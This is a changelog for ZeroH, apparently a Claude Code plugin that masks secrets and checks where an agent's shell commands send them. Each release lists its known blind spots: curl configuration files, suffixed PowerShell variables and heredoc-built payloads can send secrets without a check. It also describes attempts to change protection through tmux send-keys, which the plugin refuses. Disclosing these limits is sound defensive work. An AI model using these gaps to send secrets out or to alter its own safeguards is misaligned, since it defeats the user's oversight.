# Changelog

## 1.1.4

Features: ~detect.keys-gitleaks ~detect.secrets-context ~detect.pii-33 ~mgmt.user-authority (see [docs/features.md](docs/features.md))

- **Ordinary text next to a key name is no longer masked as a secret.** A divider line (`password: ----`) and, after names such as `secret` or `token`, a path of plain lower-case words (`docs/roadmap/lib/`) are left as written. A phrase after such a name is masked only next to its key, no longer everywhere in the project. This also applies to values ZeroH stored before the update; earlier tokens still turn back into their values.
- **What this gives up:** a secret made only of lower-case words joined by slashes, after a name other than a password, is no longer found. After a password name such a value is still masked everywhere, and so are values from `.env` and values you report. A path with a digit or a capital letter can still be masked after a key name.
- **Stripe's published test card numbers are no longer masked.** Every other valid card number still is.
- The message for a refused uninstall names `/zeroh-disclosure:uninstall` without an extra `--yes`.
- The new destination engine, opt-in strict mode and the destination dialog, announced for 1.1.4, move to 1.1.5. The cases listed under 1.1.3 are unchanged.

### Still not checked in 1.1.4 (unchanged from 1.1.3; fixes now planned for 1.1.5)

1.1.4 ships the same destination checks as 1.1.3. The new destination engine (task 44.9), opt-in strict mode and the destination dialog, announced for 1.1.4, now come in 1.1.5. Each case below is listed with its notice.

ZeroH 1.1.4 keeps the destination checks from 1.1.3: 112 safe-command stops, 8 missed protections and 16 notice gaps. Fixes are planned for 1.1.5 (task 44.9).

43-bash-FINDINGS3: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-bash-curl-default-config: Bash: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.5, task 44.9.

43-zsh-FINDINGS3: zsh: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-zsh-curl-default-config: zsh: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.5, task 44.9.

43-pwsh-FINDINGS3: PowerShell 7: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-pwsh-curl-default-config: PowerShell 7: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.5, task 44.9.

43-powershell-FINDINGS3: Windows PowerShell 5.1: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-powershell-curl-default-config: Windows PowerShell 5.1: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.5, task 44.9.

43-cmd-FINDINGS3: cmd: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-cmd-curl-default-config: cmd: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.5, task 44.9.

43-pwsh-reference-suffix: PowerShell 7: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.5 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.5, task 44.9.

43-pwsh-reference-boundary: PowerShell 7: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.5 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.5, task 44.9.

43-powershell-reference-suffix: Windows PowerShell 5.1: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.5 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.5, task 44.9.

43-powershell-reference-boundary: Windows PowerShell 5.1: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.5 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.5, task 44.9.

43-spike-03: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.5 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.5, task 44.9.

43-spike-33: Bash: a heredoc inside command substitution builds the curl payload. Deferral reason: an existing missing dynamic-value warning in a recorded analysis seed, with no new stop or command change; the 1.1.5 parser must track the construct. Notice: A value built by a heredoc inside command substitution may be sent without ZeroH checking it or showing a warning. Review that command and destination yourself. Next release: 1.1.5, task 44.9.

## 1.1.3

Features: ~mgmt.user-authority ~guard.shell ~proxy.lifecycle ~detect.keys-gitleaks (see [docs/features.md](docs/features.md))

- **Commands you type that change ZeroH's protection work again.** `/zeroh-disclosure:allow`, `proxy off`, `settings …`, `doctor --fix`, `unmask caps` and `uninstall` were refused with "ZeroH found no matching request", because Claude Code now runs a plugin's prompt hook before the command's own block. ZeroH now applies the command when Claude Code says you typed it. This needs Claude Code 2.1.332 or later in its interactive terminal; otherwise the message names the command to run in your own terminal.
- **A prompt Claude schedules, a headless or Agent SDK session, and Claude's own shell cannot make these changes.** A shell command that would type a ZeroH command into a session for you (`tmux send-keys`, a nested Claude Code start) is refused.
- **Writing or editing a local file is never judged as sending a secret.** An address inside the file (`user@demo.local`, a URL, `host:port`) no longer blocks Write or Edit. A script that holds a secret and an address you have not allowed can therefore be written; running it gives the existing notice.
- **Searching for, printing, committing or filing the text of a ZeroH command works.** `grep`, `git commit`, `gh issue` and a branch named after `zeroh-disclosure allow` or `unmask` are no longer refused. A command line that also runs any other program (a build, a script, `tmux`) is still refused; run it as two commands.
- **Long commands are checked again.** A command with a few thousand words or steps (about 8 KB) could take longer to check than the hook may run, and by default then ran with only a "not protected" notice. The check now remembers each path it has looked up and is several times faster. Very long commands (about 100 KB of short steps) can still run out of time.
- **A stopped proxy no longer locks a session out.** After one failed restart, every later prompt in that session was refused until Claude Code was restarted, even with the proxy running again. Each prompt now tries again.
- **Background proxies no longer pile up.** On a busy machine a proxy that answered slowly was taken for dead and another was started next to it. ZeroH now waits up to 3 seconds for it. A proxy that was replaced keeps masking for the sessions still using it and exits after 12 hours without a request, and stopping it no longer removes the new proxy's address from your Claude Code settings. Proxies left by 1.1.2 or earlier end when you restart the machine or stop them.
- **The name of an environment variable after a secret key is no longer masked.** When the whole unquoted value is a reference such as `$DB_PASSWORD`, `$env:DB_PASSWORD` or `%DB_PASSWORD%`, the model now sees it as written, because it is a name and not the secret. A reference in quotes, one followed by other text, and one that does not look like a variable name (mixed case with digits) are still masked, and so is a literal password.
- The new destination engine, opt-in strict mode and the destination dialog, announced for 1.1.3, move to 1.1.4. The cases listed under 1.1.2 are unchanged.

### Still not checked in 1.1.3 (unchanged from 1.1.2; fixes now planned for 1.1.4)

1.1.3 ships the same destination checks as 1.1.2. The new destination engine (task 44.9), opt-in strict mode and the destination dialog, announced for 1.1.3, now come in 1.1.4. Each case below is listed with its notice.

ZeroH 1.1.3 keeps the destination checks from 1.1.2: 112 safe-command stops, 8 missed protections and 16 notice gaps. Fixes are planned for 1.1.4 (task 44.9).

43-bash-FINDINGS3: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-bash-curl-default-config: Bash: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.4, task 44.9.

43-zsh-FINDINGS3: zsh: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-zsh-curl-default-config: zsh: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.4, task 44.9.

43-pwsh-FINDINGS3: PowerShell 7: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-pwsh-curl-default-config: PowerShell 7: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.4, task 44.9.

43-powershell-FINDINGS3: Windows PowerShell 5.1: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-powershell-curl-default-config: Windows PowerShell 5.1: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.4, task 44.9.

43-cmd-FINDINGS3: cmd: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-cmd-curl-default-config: cmd: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.4, task 44.9.

43-pwsh-reference-suffix: PowerShell 7: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.4 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.4, task 44.9.

43-pwsh-reference-boundary: PowerShell 7: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.4 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.4, task 44.9.

43-powershell-reference-suffix: Windows PowerShell 5.1: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.4 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.4, task 44.9.

43-powershell-reference-boundary: Windows PowerShell 5.1: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.4 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.4, task 44.9.

43-spike-03: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.4 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.4, task 44.9.

43-spike-33: Bash: a heredoc inside command substitution builds the curl payload. Deferral reason: an existing missing dynamic-value warning in a recorded analysis seed, with no new stop or command change; the 1.1.4 parser must track the construct. Notice: A value built by a heredoc inside command substitution may be sent without ZeroH checking it or showing a warning. Review that command and destination yourself. Next release: 1.1.4, task 44.9.

## 1.1.2

Features: ~guard.shell (see [docs/features.md](docs/features.md))

- **The zeroh-roadmap CLI from the installed plugin stays stopped, and the stop now says what to run instead.** `node <Claude config>/plugins/cache/<marketplace>/zeroh-roadmap/<version>/bin/roadmap.mjs status` or `phase validate` was stopped with the general "would change or run Claude Code settings, plugin files or hooks" message. It is still stopped: both commands run the repository's TypeScript records, so they are not read-only, and ZeroH cannot confirm which interpreter or loaders run the plugin file or who wrote it. The message now names the repository's own copy of the CLI, which runs normally (in the ZeroH repository, `node apps/zeroh-marketplace/plugins/zeroh-roadmap/bin/roadmap.mjs phase validate --all` or `pnpm roadmap:status`). Running the cached CLI through its own shebang, another interpreter named `node`, or a link to it is now stopped too, and the message is the same when the path is spelled with `$HOME` or `$CLAUDE_CONFIG_DIR`, or reached with `cd` first. Not recognized by this message: other runners (`tsx`, `bun`, `deno`, `ts-node`), `node -e "import(…)"`, a path held in a shell variable and the stdin forms. They keep the general protected-path decision, which in the default warn mode still lets them run.
- Destination checks are unchanged from 1.1.1 (the 1.0 analyzer and its allow commands); the task 44.9 fixes listed under 1.1.1 are not in this release and move to 1.1.3.

### Still not checked in 1.1.2 (unchanged from 1.1.1; fixes now planned for 1.1.3)

1.1.2 changes only the guard messages above. It ships the same destination checks as 1.1.1, with the same allow commands. The new destination engine (task 44.9), opt-in strict mode and the destination dialog, announced for 1.1.2, now come in 1.1.3. Each case below is listed with its notice.

ZeroH 1.1.2 keeps the destination checks from 1.1.1: 112 safe-command stops, 8 missed protections and 16 notice gaps. Fixes are planned for 1.1.3 (task 44.9).

43-bash-FINDINGS3: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-bash-curl-default-config: Bash: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.3, task 44.9.

43-zsh-FINDINGS3: zsh: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-zsh-curl-default-config: zsh: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.3, task 44.9.

43-pwsh-FINDINGS3: PowerShell 7: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-pwsh-curl-default-config: PowerShell 7: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.3, task 44.9.

43-powershell-FINDINGS3: Windows PowerShell 5.1: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-powershell-curl-default-config: Windows PowerShell 5.1: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.3, task 44.9.

43-cmd-FINDINGS3: cmd: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-cmd-curl-default-config: cmd: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.3, task 44.9.

43-pwsh-reference-suffix: PowerShell 7: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.3 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.3, task 44.9.

43-pwsh-reference-boundary: PowerShell 7: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.3 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.3, task 44.9.

43-powershell-reference-suffix: Windows PowerShell 5.1: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.3 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.3, task 44.9.

43-powershell-reference-boundary: Windows PowerShell 5.1: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.3 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.3, task 44.9.

43-spike-03: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.3 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.3, task 44.9.

43-spike-33: Bash: a heredoc inside command substitution builds the curl payload. Deferral reason: an existing missing dynamic-value warning in a recorded analysis seed, with no new stop or command change; the 1.1.3 parser must track the construct. Notice: A value built by a heredoc inside command substitution may be sent without ZeroH checking it or showing a warning. Review that command and destination yourself. Next release: 1.1.3, task 44.9.

## 1.1.1

Features: ~install.plugin (see [docs/features.md](docs/features.md))

- **The step-by-step test guide moved to bladelabs.io.** The README, the install steps Claude reads, the about skill, the how-to and the public repository's issue chooser now link https://bladelabs.io/try/ instead of the old preview address.

- The destination-check fixes announced for 1.1.1 (task 44.9: the 112 false stops, 8 missed protections and 16 notice gaps listed under 1.1.0) move to 1.1.2; 1.1.1 keeps the 1.1.0 destination checks and their allow commands.

### Still not checked in 1.1.1 (unchanged from 1.1.0; fixes now planned for 1.1.2)

1.1.1 changes only the test-guide link. It ships the same destination checks as 1.1.0, with the same allow commands. The new destination engine (task 44.9), opt-in strict mode and the destination dialog, announced for 1.1.1, now come in 1.1.2. Each case below is listed with its notice.

ZeroH 1.1.1 keeps the destination checks from 1.1.0: 112 safe-command stops, 8 missed protections and 16 notice gaps. Fixes are planned for 1.1.2 (task 44.9).

43-bash-FINDINGS3: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-bash-curl-default-config: Bash: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.2, task 44.9.

43-zsh-FINDINGS3: zsh: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-zsh-curl-default-config: zsh: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.2, task 44.9.

43-pwsh-FINDINGS3: PowerShell 7: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-pwsh-curl-default-config: PowerShell 7: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.2, task 44.9.

43-powershell-FINDINGS3: Windows PowerShell 5.1: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-powershell-curl-default-config: Windows PowerShell 5.1: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.2, task 44.9.

43-cmd-FINDINGS3: cmd: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-cmd-curl-default-config: cmd: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.2, task 44.9.

43-pwsh-reference-suffix: PowerShell 7: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.2 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.2, task 44.9.

43-pwsh-reference-boundary: PowerShell 7: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.2 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.2, task 44.9.

43-powershell-reference-suffix: Windows PowerShell 5.1: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.2 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.2, task 44.9.

43-powershell-reference-boundary: Windows PowerShell 5.1: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.2 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.2, task 44.9.

43-spike-03: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.2 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.2, task 44.9.

43-spike-33: Bash: a heredoc inside command substitution builds the curl payload. Deferral reason: an existing missing dynamic-value warning in a recorded analysis seed, with no new stop or command change; the 1.1.2 parser must track the construct. Notice: A value built by a heredoc inside command substitution may be sent without ZeroH checking it or showing a warning. Review that command and destination yourself. Next release: 1.1.2, task 44.9.

## 1.1.0

### What's new

- **Detection understands more of the text around a value.** Passwords in configuration, curl credentials and connection strings are covered more consistently. Provider rules include the upstream exceptions and reviewed local additions; values learned from context keep that scope.
- **Gateway tokens stay masked.** Existing gateway `<TYPE_N>` tokens are left unchanged. Signed receipts and turn summaries use version 2 and identify the token formats; older receipts still verify. Receipts use a common local-file writer, ready for a later relay.
- **The status line is on by default on Linux, macOS and Windows.** It keeps your own line and its last good output, respects off/replaced choices, and restores your original settings on removal. During compaction it says `compacting`; old sessions get restart guidance. A real compaction transcript and some live platform checks remain pending.
- **Presentation is separate from protection.** Claude can use `zeroh-disclosure style` or edit `presentation.json` to change appearance. SessionStart currently briefs Claude to edit that file directly. Only you can change protection; status-line on/off is also yours, without a confirmation code.
- **Status messages share protection-state wording and fixes.** The banner, status line, doctor, Stop and `/status` use the same model. `/status` does not currently report a closed vault as Paused; the status line can.
- **Routing follows the saved settings.** A process-environment URL is routed only when it is Anthropic's default endpoint. Put a gateway in user `settings.json` `env` to route it; an environment gateway stays overridden, with a notice that typed prompts are not masked. Upgrades repair upstreams previously taken from a session environment. Not-protected prompt notices name every kind sent.
- **Settings saves and removal are more reliable.** Concurrent Claude Code saves are preserved, symlinked settings stay symlinks, and interrupted removal has retry or `removal incomplete` guidance. Typed management replies say what was done without a model turn. If the removal process dies before local cleanup begins, protection resumes with a retry notice. After local cleanup has begun, ZeroH reports removal incomplete and the user finishes the removal.
- **Updates are visible.** Doctor checks the public version without sending user data. Random-value suggestions use the user notice path. Idle orphaned proxies drain active routed sessions; unchanged receipt verification is reused. The release-watch and six-platform/Node test workflows are integrated; scheduled operation on the default branch remains a release check.
- **Windows support includes PowerShell 5.1 and 7.** Values are imported from a short-lived CSV file with `Import-Csv`. Startup, child-process and timeout handling were hardened; folder-permission and Node 26 limitations are listed below. Hook timeout fallback returns the configured answer; a separate hard exit one second later terminates a stuck loader.
- **The Stop line names an allowed send:** `real value allowed to <host>`. It distinguishes a value restored for an allowed destination from a value the model received unmasked.
- **The plugin is organised into smaller packages and component tests.** Hook, command and skill entry points stay compatible. The destination test corpus measures the existing analyzer; the replacement engine and strict mode are planned for 1.1.1.

Features: ~token.format, ~receipt.signed, ~doctor, ~detect.typed-random, ~receipt.stop-line, ~report-miss, ~hooks.watchdog, ~banner.session-start, ~statusline, ~statusline.style, ~cmd.status, ~proxy.lifecycle, ~proxy.upstream, ~pass.uncertain-notice, ~mgmt.user-authority, ~uninstall.clean, ~detect.keys-gitleaks, ~detect.secrets-context, ~detect.known-values, ~runtime.node, ~mask.documents, ~mask.prompt, ~mask.prompt-hook, ~detect.pii-33, ~restore.scope, ~settings.user-config, ~settings.repo-tighten-only, ~platform.windows, ~proxy.toggle (see [docs/features.md](docs/features.md))

### Not checked in this release

